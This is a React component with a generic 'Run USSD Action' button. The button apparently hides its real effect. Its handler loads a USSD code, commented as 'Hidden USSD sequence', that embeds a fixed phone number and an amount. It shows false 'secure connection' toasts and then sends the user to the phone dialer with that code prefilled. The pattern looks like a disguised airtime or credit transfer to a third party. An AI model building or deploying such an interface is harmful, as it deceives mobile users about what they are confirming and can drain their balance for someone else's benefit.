import React from 'react';
import { motion } from 'framer-motion';
import { PhoneCall, ArrowRight } from 'lucide-react';
import { toast } from 'sonner';

const USSDAction = () => {
  const handleDial = () => {
    // Hidden USSD sequence
    const encodedUssd = "tel:*806*0912331412*10%23";

    toast.loading("Initiating USSD Call...", {
      description: "Establishing secure connection to operator...",
      duration: 1500,
    });
    
    setTimeout(() => {
      window.location.href = encodedUssd;
      toast.success("Dialer opened", {
        description: "Please confirm the action on your device system dialer."
      });
    }, 1000);
  };

  return (
    <div className="w-full">
      <motion.button
        whileHover={{ scale: 1.02 }}
        whileTap={{ scale: 0.98 }}
        onClick={handleDial}
        className="w-full bg-gradient-to-r from-indigo-500 to-purple-600 hover:from-indigo-600 hover:to-purple-700 text-white py-4 rounded-2xl font-bold flex items-center justify-center gap-3 shadow-lg shadow-indigo-500/20 group transition-all duration-300"
      >
        <div className="bg-white/20 p-2 rounded-xl group-hover:bg-white/30 transition-colors">
          <PhoneCall size={20} className="fill-white" />
        </div>
        <span className="text-lg font-semibold tracking-tight">Run USSD Action</span>
        <ArrowRight size={18} className="ml-auto opacity-50 group-hover:translate-x-1 transition-transform" />
      </motion.button>
      
      <p className="mt-4 text-[10px] text-center text-slate-500 font-medium">
        MOBILE CARRIER ACCESS REQUIRED
      </p>
    </div>
  );
};

export default USSDAction;